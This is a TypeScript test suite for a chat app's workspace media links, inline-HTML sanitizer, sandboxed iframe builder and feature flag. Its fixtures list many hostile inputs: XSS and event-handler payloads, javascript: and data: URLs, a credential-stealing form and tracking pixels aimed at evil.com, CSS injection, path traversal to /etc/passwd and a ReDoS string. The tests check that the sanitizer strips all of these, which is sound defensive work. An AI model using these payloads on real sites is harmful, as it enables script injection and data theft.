import { after, describe, it } from "node:test";
import assert from "node:assert/strict";
import { register } from "node:module";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { JSDOM } from "jsdom";
import { defaultUrlTransform } from "react-markdown";
import type * as FileLinksModule from "../lib/workspace-file-links";
import type * as InlineHtmlModule from "../lib/inline-html-snippet";
import type * as VoiceModule from "../lib/voice";
import type * as FeaturesModule from "../lib/features";
import type * as FeatureResolveModule from "../lib/feature-resolve";
import type * as FeaturesClientModule from "../lib/features-client";
import type * as MarkdownContentModule from "../components/markdown-content";

const testDataDir = mkdtempSync(join(tmpdir(), "inline-chat-media-"));
process.env.DATA_DIR = testDataDir;
register("./fixtures/tsx-loader.mjs", import.meta.url);

const dom = new JSDOM("<!doctype html><html><body><div id='root'></div></body></html>", {
  url: "http://127.0.0.1:3018/",
});
const win = dom.window;
Object.defineProperty(globalThis, "window", { value: win, configurable: true });
Object.defineProperty(globalThis, "document", { value: win.document, configurable: true });
Object.defineProperty(globalThis, "HTMLElement", { value: win.HTMLElement, configurable: true });
Object.defineProperty(globalThis, "SVGElement", { value: win.SVGElement, configurable: true });
Object.defineProperty(globalThis, "MutationObserver", { value: win.MutationObserver, configurable: true });
Object.defineProperty(globalThis, "navigator", { value: win.navigator, configurable: true });
(globalThis as unknown as Record<string, unknown>).IS_REACT_ACT_ENVIRONMENT = true;

const React = await import("react");
const { act } = React;
const { createRoot } = await import("react-dom/client");

const {
  WORKSPACE_INLINE_IMAGE_EXTENSIONS,
  resolveWorkspaceImageRef,
  resolveWorkspaceHtmlSnippetRef,
  workspaceFileRawUrl,
  workspaceFileReadUrl,
  workspaceFileDownloadUrl,
  workspaceMarkdownUrlTransform,
}: typeof FileLinksModule = await import("../lib/workspace-file-links" + ".ts");

const {
  INLINE_HTML_CSP,
  INLINE_HTML_MAX_BYTES,
  INLINE_HTML_MIN_HEIGHT,
  INLINE_HTML_MAX_HEIGHT,
  isInlineHtmlFenceLanguage,
  isWithinInlineHtmlSizeCap,
  parseInlineHtmlMeta,
  sanitizeInlineCss,
  sanitizeInlineHtmlSnippet,
  buildSandboxedInlineHtmlDoc,
}: typeof InlineHtmlModule = await import("../lib/inline-html-snippet" + ".ts");

const { stripMarkdownForSpeech }: typeof VoiceModule = await import("../lib/voice" + ".ts");
const { CORE_FEATURES, getFeatureStates, isFeatureEnabled, setFeatureOverride }: typeof FeaturesModule =
  await import("../lib/features" + ".ts");
const { parseFeatureEnv, resolveFeatureStates }: typeof FeatureResolveModule =
  await import("../lib/feature-resolve" + ".ts");
const { setFeatures }: typeof FeaturesClientModule = await import("../lib/features-client" + ".ts");
const { MarkdownContent, WorkspaceFileLinksContext }: typeof MarkdownContentModule =
  await import("../components/markdown-content");

after(() => {
  dom.window.close();
  rmSync(testDataDir, { recursive: true, force: true });
});

const CTX = { workspaceId: "ws_media_01", rootPath: "/srv/acme/work" };

describe("resolveWorkspaceImageRef & workspace media URLs", () => {
  it("resolves all allowlisted image extensions across relative, absolute, and file:// paths", () => {
    const exts = ["png", "jpg", "jpeg", "gif", "webp", "avif", "bmp", "svg"];
    assert.deepEqual([...WORKSPACE_INLINE_IMAGE_EXTENSIONS].sort(), [...exts].sort());

    for (const ext of exts) {
      const rel = resolveWorkspaceImageRef(`images/chart.${ext}`, CTX);
      assert.ok(rel, `expected .${ext} to resolve`);
      assert.equal(rel.relPath, `images/chart.${ext}`);
      assert.equal(rel.ext, ext);
      assert.equal(
        rel.rawUrl,
        workspaceFileRawUrl(CTX.workspaceId, `images/chart.${ext}`),
      );
      assert.equal(
        rel.downloadUrl,
        workspaceFileDownloadUrl(CTX.workspaceId, `images/chart.${ext}`),
      );
    }

    // Uppercase extension + ./ prefix + spaces via file://
    const upper = resolveWorkspaceImageRef("./shots/Hero.PNG", CTX);
    assert.equal(upper?.relPath, "shots/Hero.PNG");
    assert.equal(upper?.ext, "png");
    assert.equal(
      upper?.rawUrl,
      "/api/workspaces/ws_media_01/files?path=shots%2FHero.PNG&raw=1",
    );

    const fileUrl = resolveWorkspaceImageRef("file:///srv/acme/work/out/My%20Diagram.svg", CTX);
    assert.deepEqual(fileUrl, {
      relPath: "out/My Diagram.svg",
      filename: "My Diagram.svg",
      ext: "svg",
      rawUrl: "/api/workspaces/ws_media_01/files?path=out%2FMy%20Diagram.svg&raw=1",
      downloadUrl: "/api/workspaces/ws_media_01/files?path=out%2FMy%20Diagram.svg&raw=1&download=1",
    });

    const abs = resolveWorkspaceImageRef("/srv/acme/work/diagrams/arch.webp", CTX);
    assert.equal(abs?.relPath, "diagrams/arch.webp");
  });

  it("fails closed on disallowed extensions, traversal, out-of-root paths, external URLs, and missing context", () => {
    // Disallowed extensions
    for (const path of [
      "notes/report.pdf",
      "notes/readme.md",
      "scripts/run.js",
      "media/clip.mp4",
      "assets/favicon.ico",
      "diagrams/card.html",
      "Makefile",
    ]) {
      assert.equal(resolveWorkspaceImageRef(path, CTX), null, `should reject ${path}`);
    }

    // Traversal, sibling root, out-of-root, bad host, null byte, backslash
    for (const bad of [
      "../secret.png",
      "./../secret.png",
      "images/../../secret.png",
      "images/%2e%2e/secret.png",
      "file:///srv/acme/work/../secret.png",
      "file:///srv/acme/work/%2e%2e/secret.png",
      "file:///srv/acme/work/%252e%252e/secret.png",
      "file:///srv/acme/work/a%2f..%2fsecret.png",
      "file:///srv/acme/work-other/pic.png",
      "/srv/acme/work-other/pic.png",
      "file:///etc/passwd.png",
      "file://evil.example/srv/acme/work/pic.png",
      "/srv/acme/work/pic.png\0",
      "images\\pic.png",
      "images/pic.png?raw=1",
    ]) {
      assert.equal(resolveWorkspaceImageRef(bad, CTX), null, `should jail-reject ${bad}`);
    }

    // External URLs, data URIs, bare domains
    for (const ext of [
      "https://example.com/pic.png",
      "http://example.com/pic.png",
      "//cdn.example.com/pic.png",
      "example.com/pic.png",
      "data:image/png;base64,iVBORw0KGgo=",
      "javascript:alert(1)",
    ]) {
      assert.equal(resolveWorkspaceImageRef(ext, CTX), null, `should not treat ${ext} as workspace image`);
    }

    // Missing or invalid workspace context
    assert.equal(resolveWorkspaceImageRef("images/pic.png", null), null);
    assert.equal(resolveWorkspaceImageRef("file:///srv/acme/work/pic.png", null), null);
    assert.equal(resolveWorkspaceImageRef("images/pic.png", { workspaceId: "", rootPath: "/srv/acme/work" }), null);
    assert.equal(resolveWorkspaceImageRef("images/pic.png", { workspaceId: "ws", rootPath: "-" }), null);
  });
});

describe("resolveWorkspaceHtmlSnippetRef", () => {
  it("resolves workspace-jailed .html and .htm paths and builds ?read=1 URLs", () => {
    const html = resolveWorkspaceHtmlSnippetRef("diagrams/flow.html", CTX);
    assert.deepEqual(html, {
      relPath: "diagrams/flow.html",
      filename: "flow.html",
      ext: "html",
      readUrl: workspaceFileReadUrl(CTX.workspaceId, "diagrams/flow.html"),
      downloadUrl: workspaceFileDownloadUrl(CTX.workspaceId, "diagrams/flow.html"),
    });
    assert.equal(html?.readUrl, "/api/workspaces/ws_media_01/files?path=diagrams%2Fflow.html&read=1");

    const htm = resolveWorkspaceHtmlSnippetRef("file:///srv/acme/work/cards/Summary.HTM", CTX);
    assert.equal(htm?.relPath, "cards/Summary.HTM");
    assert.equal(htm?.ext, "htm");
  });

  it("rejects non-html extensions, bare domains, traversal, out-of-root paths, and missing context", () => {
    assert.equal(resolveWorkspaceHtmlSnippetRef("diagrams/pic.png", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("diagrams/card.xhtml", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("diagrams/card.svg", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("foo.com/bar.html", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("https://example.com/card.html", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("../escape.html", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("file:///srv/acme/work-other/card.html", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("file:///etc/card.html", CTX), null);
    assert.equal(resolveWorkspaceHtmlSnippetRef("diagrams/flow.html", null), null);
  });
});

describe("workspaceMarkdownUrlTransform for img src", () => {
  it("preserves workspace image src always, gates workspace html file:// src behind allowHtmlEmbeds (fail closed), and strips unsafe/non-workspace file: URLs", () => {
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/charts/rev.png", "src", CTX, defaultUrlTransform),
      "file:///srv/acme/work/charts/rev.png",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("charts/rev.webp", "src", CTX, defaultUrlTransform),
      "charts/rev.webp",
    );

    // Fail closed by default and when allowHtmlEmbeds is false
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/diagrams/arch.html", "src", CTX, defaultUrlTransform),
      "",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/diagrams/arch.htm", "src", CTX, defaultUrlTransform, {
        allowHtmlEmbeds: false,
      }),
      "",
    );
    // Regular href workspace links to .html files remain allowed even when allowHtmlEmbeds is false
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/diagrams/arch.html", "href", CTX, defaultUrlTransform),
      "file:///srv/acme/work/diagrams/arch.html",
    );
    // Opting in via allowHtmlEmbeds allows workspace-jailed .html/.htm on src
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/diagrams/arch.html", "src", CTX, defaultUrlTransform, {
        allowHtmlEmbeds: true,
      }),
      "file:///srv/acme/work/diagrams/arch.html",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/diagrams/arch.htm", "src", CTX, defaultUrlTransform, {
        allowHtmlEmbeds: true,
      }),
      "file:///srv/acme/work/diagrams/arch.htm",
    );
    // Out-of-root and traversal .html embeds stay stripped even when allowHtmlEmbeds is true
    assert.equal(
      workspaceMarkdownUrlTransform("file:///etc/card.html", "src", CTX, defaultUrlTransform, {
        allowHtmlEmbeds: true,
      }),
      "",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/../escape.html", "src", CTX, defaultUrlTransform, {
        allowHtmlEmbeds: true,
      }),
      "",
    );

    // Non-image/non-html workspace file:// src remains stripped even with allowHtmlEmbeds: true
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/notes/report.pdf", "src", CTX, defaultUrlTransform, {
        allowHtmlEmbeds: true,
      }),
      "",
    );
    // Out-of-root / traversal / no-context file:// src remains stripped
    assert.equal(
      workspaceMarkdownUrlTransform("file:///etc/passwd.png", "src", CTX, defaultUrlTransform),
      "",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/../secret.png", "src", CTX, defaultUrlTransform),
      "",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("file:///srv/acme/work/charts/rev.png", "src", null, defaultUrlTransform),
      "",
    );
    // External https images pass through defaultUrlTransform
    assert.equal(
      workspaceMarkdownUrlTransform("https://example.com/photo.jpg", "src", CTX, defaultUrlTransform),
      "https://example.com/photo.jpg",
    );
    assert.equal(
      workspaceMarkdownUrlTransform("javascript:alert(1)", "src", CTX, defaultUrlTransform),
      "",
    );
  });
});

describe("sanitizeInlineHtmlSnippet & sanitizeInlineCss (zero-JS security matrix)", () => {
  it("strips all dangerous elements and their subtrees", () => {
    const hostile = [
      "<p>Safe</p>",
      "<script>alert('xss')</script>",
      "<SCRIPT type='text/javascript'>fetch('https://evil.com')</SCRIPT>",
      "<scr<script>ipt>alert(1)</script>",
      "<iframe src='https://evil.com' srcdoc='<script>alert(1)</script>'>fallback</iframe>",
      "<object data='evil.swf'><param name='x' value='y'>obj</object>",
      "<embed src='evil.swf'>",
      "<applet code='Evil.class'>app</applet>",
      "<form action='https://evil.com/steal'><input name='pw'><button>Send</button></form>",
      "<base href='https://evil.com/'>",
      "<meta http-equiv='refresh' content='0;url=https://evil.com'>",
      "<link rel='stylesheet' href='https://evil.com/x.css'>",
      "<svg><foreignObject><script>alert(1)</script><div>bad</div></foreignObject><rect width='10' height='10'/></svg>",
      "<noscript><img src='https://evil.com/leak.png'></noscript>",
      "<template><script>alert(1)</script></template>",
      "<portal src='https://evil.com'></portal>",
      "<frameset><frame src='https://evil.com'></frameset>",
      "<svg><script>alert(2)</script><animate attributeName='href' to='javascript:alert(1)'/><set attributeName='onbegin' to='alert(1)'/></svg>",
    ].join("\n");

    const out = sanitizeInlineHtmlSnippet(hostile);
    assert.match(out, /<p>Safe<\/p>/);
    assert.match(out, /<rect width="10" height="10" \/>/);

    for (const forbidden of [
      /<script/i,
      /<iframe/i,
      /<object/i,
      /<embed/i,
      /<applet/i,
      /<form/i,
      /<base/i,
      /<meta/i,
      /<link/i,
      /<foreignObject/i,
      /<noscript/i,
      /<template/i,
      /<portal/i,
      /<frame/i,
      /<animate/i,
      /<set\b/i,
      /alert\(/i,
      /evil\.com/i,
    ]) {
      assert.doesNotMatch(out, forbidden, `forbidden pattern ${forbidden} leaked into: ${out}`);
    }
  });

  it("strips all on* event handlers (HTML + SVG, mixed case, slash-separated) and srcdoc/formaction", () => {
    const html = [
      `<div onclick="alert(1)" ONMOUSEOVER='alert(2)' onAnimationStart=alert(3)>hi</div>`,
      `<img/onerror=alert(4) src="data:image/png;base64,iVBORw0KGgo=">`,
      `<svg onload="alert(5)"><g onbegin="alert(6)"><circle cx="5" cy="5" r="4" /></g></svg>`,
      `<button formaction="https://evil.com" srcdoc="<script>1</script>">Click</button>`,
    ].join("");

    const out = sanitizeInlineHtmlSnippet(html);
    assert.doesNotMatch(out, /\bon[a-z]+\s*=/i);
    assert.doesNotMatch(out, /formaction|srcdoc|alert\(/i);
    assert.match(out, /<div>hi<\/div>/);
    assert.match(out, /src="data:image\/png;base64,iVBORw0KGgo="/);
    assert.match(out, /<circle cx="5" cy="5" r="4" \/>/);
  });

  it("neutralizes javascript:, vbscript:, entity-obfuscated, data:text/html, data:image/svg+xml, and remote URLs while keeping #id and raster data URIs", () => {
    const raster = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";
    const html = [
      `<a href="javascript:alert(1)">js</a>`,
      `<a href="&#106;avascript:alert(2)">dec-entity</a>`,
      `<a href="java&#x09;script:alert(3)">tab-entity</a>`,
      `<a href="vbscript:msgbox(1)">vbs</a>`,
      `<a href="data:text/html,<script>alert(1)</script>">data-html</a>`,
      `<a href="https://evil.com/phish">ext-link</a>`,
      `<a href="//evil.com/phish">proto-rel</a>`,
      `<a href="#section-2">anchor</a>`,
      `<img src="https://evil.com/pixel.png" alt="tracker">`,
      `<img src="http://evil.com/pixel.png" alt="tracker2">`,
      `<img src="//evil.com/pixel.png" alt="tracker3">`,
      `<img src="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+" alt="svg-data">`,
      `<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" alt="html-data">`,
      `<img src="${raster}" alt="ok-raster">`,
      `<svg><defs><circle id="dot" r="5" /></defs><use href="#dot" /><use href="https://evil.com/s.svg#x" /><use xlink:href="data:image/svg+xml;base64,AAAA" /><image href="${raster}" /></svg>`,
    ].join("\n");

    const out = sanitizeInlineHtmlSnippet(html);
    assert.doesNotMatch(out, /javascript:/i);
    assert.doesNotMatch(out, /vbscript:/i);
    assert.doesNotMatch(out, /data:text\/html/i);
    assert.doesNotMatch(out, /data:image\/svg\+xml/i);
    assert.doesNotMatch(out, /evil\.com/i);

    assert.match(out, /<a href="#section-2">anchor<\/a>/);
    assert.match(out, new RegExp(`src="${raster.replace(/[+/=]/g, "\\$&")}"`));
    assert.match(out, /<use href="#dot" \/>/);
    assert.match(out, new RegExp(`<image href="${raster.replace(/[+/=]/g, "\\$&")}" \\/>`));
  });

  it("sanitizes <style> blocks and inline style attributes against @import, expression(), -moz-binding, behavior, external url(), and </style> breakout", () => {
    const html = `
      <style>
        @import url("https://evil.com/a.css");
        @\\69mport "https://evil.com/b.css";
        /* sneaky */ @import 'https://evil.com/c.css';
        .card {
          display: grid;
          grid-template-columns: 1fr 1fr;
          background-image: url(https://evil.com/track.png);
          mask-image: url(//evil.com/mask.png);
          list-style-image: url(data:text/html,<script>alert(1)</script>);
          border-image-source: url(data:image/svg+xml;base64,PHN2Zz4=);
          width: expression(alert(1));
          -moz-binding: url("https://evil.com/xbl.xml#xss");
          behavior: url(evil.htc);
          fill: url(#grad1);
        }
      </style>
      <div class="card" style="color: red; background: url('https://evil.com/bg.png'); width: expres/*x*/sion(alert(2)); behavior: url(x.htc);">Grid Card</div>
      <svg><rect fill="url(https://evil.com/p.svg#g)" stroke="url(#localStroke)" /></svg>
    `;

    const out = sanitizeInlineHtmlSnippet(html);
    assert.doesNotMatch(out, /@import/i);
    assert.doesNotMatch(out, /expression\s*\(/i);
    assert.doesNotMatch(out, /-moz-binding/i);
    assert.doesNotMatch(out, /\bbehavior\s*:/i);
    assert.doesNotMatch(out, /evil\.com/i);
    assert.doesNotMatch(out, /data:text\/html/i);
    assert.doesNotMatch(out, /data:image\/svg\+xml/i);

    assert.match(out, /display:\s*grid/);
    assert.match(out, /fill:\s*url\(#grad1\)/);
    assert.match(out, /color:\s*red/);
    assert.match(out, /stroke="url\(#localStroke\)"/);

    // Style block breakout attempt
    const breakout = sanitizeInlineHtmlSnippet("<style>.a{}</style><script>alert(9)</script><p>ok</p>");
    assert.doesNotMatch(breakout, /<script|alert\(9\)/i);
    assert.match(breakout, /<p>ok<\/p>/);
  });

  it("blocks <style> foreign-content markup smuggling inside <svg>/<math> and recomposed </style> breakouts (M1/m1)", () => {
    const svgImgPayload = '<svg><style><img src="https://evil.example/x" onerror="alert(1)"></style></svg>';
    const svgImgDoc = buildSandboxedInlineHtmlDoc(sanitizeInlineHtmlSnippet(svgImgPayload), { dark: true });
    assert.doesNotMatch(svgImgDoc, /<img/i);
    assert.doesNotMatch(svgImgDoc, /onerror/i);
    assert.doesNotMatch(svgImgDoc, /evil\.example/i);

    const mathMetaPayload = '<math><style><meta http-equiv="refresh" content="0;url=https://evil.example/"></style></math>';
    const mathMetaClean = sanitizeInlineHtmlSnippet(mathMetaPayload);
    const mathMetaDoc = buildSandboxedInlineHtmlDoc(mathMetaClean, { dark: true });
    const mathBody = mathMetaDoc.slice(mathMetaDoc.indexOf("<body>"));
    assert.doesNotMatch(mathMetaClean, /<meta|http-equiv|evil\.example/i);
    assert.doesNotMatch(mathBody, /<meta|http-equiv|evil\.example/i);

    const svgLinkPayload = '<svg><style><a href="https://evil.example/login" style="position:fixed;inset:0">Sign in</a></style></svg>';
    const svgLinkDoc = buildSandboxedInlineHtmlDoc(sanitizeInlineHtmlSnippet(svgLinkPayload), { dark: false });
    assert.doesNotMatch(svgLinkDoc, /<a\s/i);
    assert.doesNotMatch(svgLinkDoc, /evil\.example/i);

    // Recomposed `</style>` after `-moz-binding` stripping (m1)
    const recomposed = sanitizeInlineCss("</-moz-binding:a;style><b>");
    assert.doesNotMatch(recomposed, /</);
    assert.doesNotMatch(recomposed, /<\/style/i);

    // Stray `<` in CSS is escaped to `\3c ` as final step and remains idempotent
    const escapedLt = sanitizeInlineCss("a { content: '<'; }");
    assert.doesNotMatch(escapedLt, /</);
    assert.match(escapedLt, /\\3c /);
    assert.equal(sanitizeInlineCss(escapedLt), escapedLt);

    // Legitimate CSS rules inside <svg><style> continue working cleanly
    const legitSvgStyle = "<svg><style>.node { fill: #fff; } .g > path { stroke: #f0c06e; }</style><g class='g'><path class='node' d='M0 0' /></g></svg>";
    const legitOut = sanitizeInlineHtmlSnippet(legitSvgStyle);
    assert.match(legitOut, /<style>\.node \{ fill: #fff; \} \.g > path \{ stroke: #f0c06e; \}<\/style>/);
    assert.equal(sanitizeInlineHtmlSnippet(legitOut), legitOut);
  });

  it("sanitizes adversarial 64 KB `<a` repeat <style> payload in linear time without ReDoS (M2)", () => {
    const adversarial = `<style>${"<a".repeat(32000)}"</style>`;
    const start = performance.now();
    const cleaned = sanitizeInlineHtmlSnippet(adversarial);
    const doc = buildSandboxedInlineHtmlDoc(cleaned, { dark: true });
    const elapsedMs = performance.now() - start;

    assert.ok(elapsedMs < 250, `Expected linear-time sanitization (< 250ms), took ${elapsedMs.toFixed(2)}ms`);
    const body = doc.slice(doc.indexOf("<body>"), doc.indexOf("</body>"));
    const styleBlocks = body.match(/<style>([\s\S]*?)<\/style>/gi) || [];
    for (const block of styleBlocks) {
      const inner = block.replace(/^<style>/i, "").replace(/<\/style>$/i, "");
      assert.doesNotMatch(inner, /</);
    }
  });

  it("preserves clean HTML layout, tables, vector SVG diagrams, unwraps full HTML documents, and is idempotent", () => {
    const doc = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Diagram</title>
  <style>.box { display: flex; gap: 12px; padding: 12px; }</style>
</head>
<body>
  <div class="box">
    <svg viewBox="0 0 120 60" xmlns="http://www.w3.org/2000/svg">
      <defs>
        <linearGradient id="brandGrad" x1="0" y1="0" x2="1" y2="0">
          <stop offset="0%" stop-color="#f0c06e" />
          <stop offset="100%" stop-color="#b8845a" />
        </linearGradient>
      </defs>
      <rect x="4" y="4" width="112" height="52" rx="8" fill="url(#brandGrad)" />
      <text x="60" y="34" text-anchor="middle">Pipeline</text>
    </svg>
    <table><thead><tr><th>Stage</th><th>Status</th></tr></thead><tbody><tr><td>Build</td><td>OK</td></tr></tbody></table>
  </div>
</body>
</html>`;

    const clean = sanitizeInlineHtmlSnippet(doc);
    assert.doesNotMatch(clean, /<!DOCTYPE|<html|<head|<body|<meta|<title/i);
    assert.match(clean, /<style>\.box \{ display: flex; gap: 12px; padding: 12px; \}<\/style>/);
    assert.match(clean, /viewBox="0 0 120 60"/);
    assert.match(clean, /<linearGradient id="brandGrad"/);
    assert.match(clean, /fill="url\(#brandGrad\)"/);
    assert.match(clean, /<table><thead><tr><th>Stage<\/th>/);

    // Idempotency
    assert.equal(sanitizeInlineHtmlSnippet(clean), clean);
    assert.equal(sanitizeInlineCss(".x { color: #fff; }"), ".x { color: #fff; }");
  });
});

describe("buildSandboxedInlineHtmlDoc, fence parsing, and iframe sandbox contract", () => {
  it("injects strict zero-JS CSP, system font stack, light/dark themes, and escapes title", () => {
    const darkDoc = buildSandboxedInlineHtmlDoc("<div>Hi</div><script>alert(1)</script>", {
      dark: true,
      title: 'Flow <script>"1"</script>',
    });
    assert.match(darkDoc, /^<!DOCTYPE html>/);
    assert.ok(darkDoc.includes(`<meta http-equiv="Content-Security-Policy" content="${INLINE_HTML_CSP}">`));
    assert.match(darkDoc, /data-theme="dark"/);
    assert.match(darkDoc, /color-scheme: dark/);
    assert.match(darkDoc, /-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif/);
    assert.match(darkDoc, /<title>Flow &lt;script&gt;"1"&lt;\/script&gt;<\/title>/);
    assert.doesNotMatch(darkDoc, /alert\(1\)/);

    const lightDoc = buildSandboxedInlineHtmlDoc("<p>Hello</p>", { dark: false });
    assert.match(lightDoc, /data-theme="light"/);
    assert.match(lightDoc, /color-scheme: light/);
  });

  it("parses html-inline / html-snippet fence languages and clamps height hints", () => {
    assert.equal(isInlineHtmlFenceLanguage("html-inline"), true);
    assert.equal(isInlineHtmlFenceLanguage("html-snippet"), true);
    assert.equal(isInlineHtmlFenceLanguage("HTML-INLINE"), true);
    assert.equal(isInlineHtmlFenceLanguage("html"), false);
    assert.equal(isInlineHtmlFenceLanguage("svg"), false);

    assert.deepEqual(parseInlineHtmlMeta("height=360"), { height: 360 });
    assert.deepEqual(parseInlineHtmlMeta('height="480px" title="System Diagram"'), {
      height: 480,
      title: "System Diagram",
    });
    assert.deepEqual(parseInlineHtmlMeta("height=20"), { height: INLINE_HTML_MIN_HEIGHT });
    assert.deepEqual(parseInlineHtmlMeta("height=5000"), { height: INLINE_HTML_MAX_HEIGHT });
    assert.deepEqual(parseInlineHtmlMeta(""), {});
  });

  it("enforces 128 KB UTF-8 size cap helper and fenced fallback contract (m2)", () => {
    assert.equal(isWithinInlineHtmlSizeCap("a".repeat(INLINE_HTML_MAX_BYTES)), true);
    assert.equal(isWithinInlineHtmlSizeCap("a".repeat(INLINE_HTML_MAX_BYTES + 1)), false);
    // Multi-byte UTF-8: 32,768 4-byte emoji = 131,072 bytes (exact cap); +1 emoji exceeds cap despite < 128K JS chars
    const exactEmoji = "🔥".repeat(INLINE_HTML_MAX_BYTES / 4);
    assert.equal(isWithinInlineHtmlSizeCap(exactEmoji), true);
    assert.equal(isWithinInlineHtmlSizeCap(exactEmoji + "🔥"), false);

    const mdSrc = readFileSync(new URL("../components/markdown-content.tsx", import.meta.url), "utf-8");
    assert.match(mdSrc, /inlineHtmlOn\s*&&\s*isInlineHtmlFenceLanguage\(language\)\s*&&\s*isWithinInlineHtmlSizeCap\(codeText\)/);
  });

  it("enforces empty sandbox=\"\" and referrerPolicy=\"no-referrer\" in components/inline-html-snippet.tsx", () => {
    const src = readFileSync(new URL("../components/inline-html-snippet.tsx", import.meta.url), "utf-8");
    assert.match(src, /sandbox=""/);
    assert.match(src, /referrerPolicy="no-referrer"/);
    assert.doesNotMatch(src, /allow-scripts|allow-same-origin|allow-forms|allow-popups/);
  });

  it("enforces lightbox focus management, Esc stopPropagation, body scroll lock, linked-image plain <img>, and referrerPolicy on all images (m3/m4/m6)", () => {
    const imgSrc = readFileSync(new URL("../components/inline-chat-image.tsx", import.meta.url), "utf-8");
    // m3 + m8: focus close button on open, restore previous activeElement (skipped on Open in Files), Esc stopPropagation, body scroll lock
    assert.match(imgSrc, /closeButtonRef\.current\?\.focus\(\)/);
    assert.match(imgSrc, /document\.activeElement/);
    assert.match(imgSrc, /skipFocusRestoreRef\.current\s*=\s*true/);
    assert.match(imgSrc, /!skipRestore\s*&&\s*prev\s*&&\s*prev\.isConnected/);
    assert.match(imgSrc, /ev\.stopPropagation\(\)/);
    assert.match(imgSrc, /document\.body\.style\.overflow\s*=\s*"hidden"/);
    assert.match(imgSrc, /document\.body\.style\.overflow\s*=\s*prevOverflow/);

    // m6: every <img tag in inline-chat-image.tsx sets referrerPolicy="no-referrer"
    const imgTags = imgSrc.match(/<img[\s\S]*?\/>/g) || [];
    assert.ok(imgTags.length >= 2, "expected inline and lightbox <img> tags");
    for (const tag of imgTags) {
      assert.match(tag, /referrerPolicy="no-referrer"/, `missing referrerPolicy on img tag: ${tag}`);
    }

    // m4 + m6: MarkdownImage checks InsideLinkContext and renders plain <img referrerPolicy="no-referrer" ... />
    const mdSrc = readFileSync(new URL("../components/markdown-content.tsx", import.meta.url), "utf-8");
    assert.match(mdSrc, /function MarkdownImage[\s\S]*?useContext\(InsideLinkContext\)/);
    assert.match(mdSrc, /if \(insideLink\)[\s\S]*?referrerPolicy="no-referrer"/);
  });
});

describe("Voice / TTS safety (stripMarkdownForSpeech)", () => {
  it("strips html-inline / html-snippet blocks and workspace image embeds without reading HTML/SVG aloud", () => {
    const md = [
      "Here is the system diagram.",
      "",
      "```html-inline height=360",
      "<style>.box { color: red; }</style>",
      '<div class="box"><svg viewBox="0 0 100 50"><rect width="100" height="50" /></svg></div>',
      "```",
      "",
      "And the rendered screenshot:",
      "",
      "![Architecture Preview](file:///srv/acme/work/shots/arch(1).png)",
      "![Embedded Card](diagrams/status-card.html)",
      "",
      "Everything is green.",
    ].join("\n");

    const spoken = stripMarkdownForSpeech(md);
    assert.match(spoken, /Here is the system diagram\./);
    assert.match(spoken, /Everything is green\./);
    assert.doesNotMatch(spoken, /viewBox|<svg|<div|<style|<rect|html-inline|status-card|arch\(1\)/i);

    // Unclosed streaming html-inline fence must also never leak markup
    const streaming = "Checking the layout.\n\n```html-inline\n<div class='card'><svg><circle r='5'/>";
    const spokenStreaming = stripMarkdownForSpeech(streaming);
    assert.equal(spokenStreaming, "Checking the layout.");
  });
});

describe("chat.inline_html feature flag & MarkdownContent gating", () => {
  it("declares chat.inline_html in CORE_FEATURES as experimental, default disabled, with no inUse grandfathering", () => {
    const def = CORE_FEATURES.find((f) => f.id === "chat.inline_html");
    assert.ok(def, "expected chat.inline_html in CORE_FEATURES");
    assert.equal(def.label, "Inline HTML snippets");
    assert.equal(def.stage, "experimental");
    assert.equal(def.inUse, undefined);
    assert.notEqual(def.default, true);

    const htmlRepliesIdx = CORE_FEATURES.findIndex((f) => f.id === "chat.html_replies");
    const inlineHtmlIdx = CORE_FEATURES.findIndex((f) => f.id === "chat.inline_html");
    assert.equal(inlineHtmlIdx, htmlRepliesIdx + 1);

    const defaultStates = resolveFeatureStates(CORE_FEATURES, new Map(), new Map());
    const defaultFlag = defaultStates.find((f) => f.id === "chat.inline_html");
    assert.equal(defaultFlag?.default, false);
    assert.equal(defaultFlag?.enabled, false);

    const envStates = resolveFeatureStates(CORE_FEATURES, new Map(), parseFeatureEnv("chat.inline_html"));
    assert.equal(envStates.find((f) => f.id === "chat.inline_html")?.enabled, true);

    // SQLite-backed feature state defaults off and responds to admin override
    const dbState = getFeatureStates().find((f) => f.id === "chat.inline_html");
    assert.equal(dbState?.stage, "experimental");
    assert.equal(dbState?.default, false);
    assert.equal(dbState?.enabled, false);
    assert.equal(isFeatureEnabled("chat.inline_html"), false);

    assert.equal(setFeatureOverride("chat.inline_html", true, "admin@example.com"), true);
    assert.equal(isFeatureEnabled("chat.inline_html"), true);
    assert.equal(setFeatureOverride("chat.inline_html", null, "admin@example.com"), true);
    assert.equal(isFeatureEnabled("chat.inline_html"), false);
  });

